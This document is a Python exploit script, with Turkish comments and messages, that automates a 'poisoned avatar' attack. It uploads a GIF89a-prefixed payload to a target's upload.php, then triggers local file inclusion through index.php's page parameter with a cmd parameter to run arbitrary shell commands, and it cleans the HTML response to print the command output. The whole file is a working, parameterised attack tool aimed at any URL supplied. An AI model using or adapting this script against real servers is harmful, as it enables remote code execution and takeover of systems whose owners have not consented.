#!/usr/bin/env python3
import requests
import re
import argparse
import os

def exploit_lfi_rce(target_base_url: str, command: str, local_gif_path: str = None) -> str:
    target_base_url = target_base_url.rstrip('/')
    
    # Varsayılan yol mantığı: Önce Desktop, yoksa Home dizini
    if local_gif_path is None:
        local_gif_path = os.path.expanduser("~/Desktop/avatar.gif")
        if not os.path.exists(local_gif_path):
            local_gif_path = os.path.expanduser("~/avatar.gif")
            
    # Yol çözümlenmesi (örn: ~ -> /root veya /home/kali)
    local_gif_path = os.path.expanduser(local_gif_path)
    
    print(f"[1] Hedef: {target_base_url}")
    print(f"[1] Komut: {command}")
    print(f"[1] Yerel Payload: {local_gif_path}")
    
    # Dosya varlık kontrolü
    if not os.path.exists(local_gif_path):
        print(f"[-] Hata: Yerel dosya bulunamadı: {local_gif_path}")
        print("[-] Lütfen dosyanın masaüstünde veya home dizininde olduğundan emin ol.")
        return ""
    
    # --- ADIM 1: Yerel Dosyayı Oku ve Yükle ---
    print("[2] Yerel payload okunup yükleniyor...")
    
    with open(local_gif_path, 'rb') as f:
        file_content = f.read()
    
    # Magic byte doğrulaması
    if not file_content.startswith(b'GIF89a'):
        print("[!] Uyarı: Dosya GIF89a magic byte ile başlamıyor.")
    
    files = {
        'avatar': ('avatar.gif', file_content, 'image/gif')
    }
    
    upload_url = f"{target_base_url}/upload.php"
    uploaded_filename = "uploads/avatar.gif"
    
    try:
        r_upload = requests.post(upload_url, files=files, timeout=10)
        if r_upload.status_code == 200:
            print(f"[+] Upload HTTP: {r_upload.status_code}")
            match = re.search(r'uploads/([a-zA-Z0-9_\-\.]+\.gif)', r_upload.text)
            if match:
                uploaded_filename = f"uploads/{match.group(1)}"
                print(f"[+] Yüklenen Dosya: {uploaded_filename}")
            else:
                print(f"[!] Dosya adı yanıtta yok, varsayılan: {uploaded_filename}")
        else:
            print(f"[-] Upload Başarısız: HTTP {r_upload.status_code}")
            print(f"[-] Yanıt: {r_upload.text[:200]}")
            return ""
    except requests.exceptions.RequestException as e:
        print(f"[-] Upload Bağlantı Hatası: {e}")
        return ""

    # --- ADIM 2: LFI/RCE Tetikleme ---
    print("[3] LFI/RCE tetikleniyor...")
    lfi_url = f"{target_base_url}/index.php"
    params = {
        "page": uploaded_filename,
        "cmd": command
    }
    
    try:
        r_lfi = requests.get(lfi_url, params=params, timeout=15)
        if r_lfi.status_code != 200:
            print(f"[-] LFI Hatası: HTTP {r_lfi.status_code}")
            return ""
        
        print(f"[+] LFI HTTP: {r_lfi.status_code}")
        
        # --- ADIM 3: Çıktı Yakalama ve Temizleme ---
        # 1. <style>, <script> ve <title> bloklarını sil
        clean_text = re.sub(r'<style[^>]*>.*?</style>', '', r_lfi.text, flags=re.DOTALL)
        clean_text = re.sub(r'<script[^>]*>.*?</script>', '', clean_text, flags=re.DOTALL)
        clean_text = re.sub(r'<title[^>]*>.*?</title>', '', clean_text, flags=re.DOTALL)
        
        # 2. HTML taglarını kaldır
        clean_text = re.sub(r'<[^>]+>', '', clean_text)
        
        # 3. GIF89a prefix'ini temizle
        clean_text = re.sub(r'GIF89a', '', clean_text)
        
        # 4. Form içeriğini filtrele
        clean_text = clean_text.replace("Kullanıcı Profil Avatarı Yükle", "")
        clean_text = clean_text.replace("Hesabınız için hareketli bir profil resmi belirleyin. Güvenlik gereği yalnızca .GIF formatı kabul edilmektedir.", "")
        clean_text = clean_text.replace("GIF Yükle", "")
        
        # 5. Boşlukları temizle
        clean_text = re.sub(r'\s+', ' ', clean_text).strip()
        
        # 6. Sonucu döndür
        if clean_text:
            print(f"[+] Komut Çıktısı:\n{'-'*40}\n{clean_text}\n{'-'*40}")
            return clean_text
        else:
            print("[-] Komut çıktısı bulunamadı.")
            print(f"[-] Ham Yanıt (ilk 500 karakter):\n{r_lfi.text[:500]}")
            return ""
            
    except requests.exceptions.RequestException as e:
        print(f"[-] LFI Bağlantı Hatası: {e}")
        return ""

def main():
    parser = argparse.ArgumentParser(description='Zehirli Avatar LFI/RCE Otomasyon Betiği')
    parser.add_argument('--target', required=True, help='Hedef URL')
    parser.add_argument('--cmd', default='whoami', help='Çalıştırılacak shell komutu')
    parser.add_argument('--gif', default=None, help='Yerel avatar.gif dosyasının yolu (varsayılan: ~/Desktop/avatar.gif veya ~/avatar.gif)')
    args = parser.parse_args()
    
    if not args.target.startswith(('http://', 'https://')):
        args.target = f"http://{args.target}"
        
    print(f"[*] Zehirli Avatar LFI/RCE Otomasyonu Başlatılıyor...")
    print("="*50)
    result = exploit_lfi_rce(args.target, args.cmd, args.gif)
    if result:
        print(f"[*] İşlem Başarılı.")
    else:
        print(f"[*] İşlem Tamamlandı ancak çıktı yakalanamadı.")
    print("="*50)

if __name__ == "__main__":
    main()
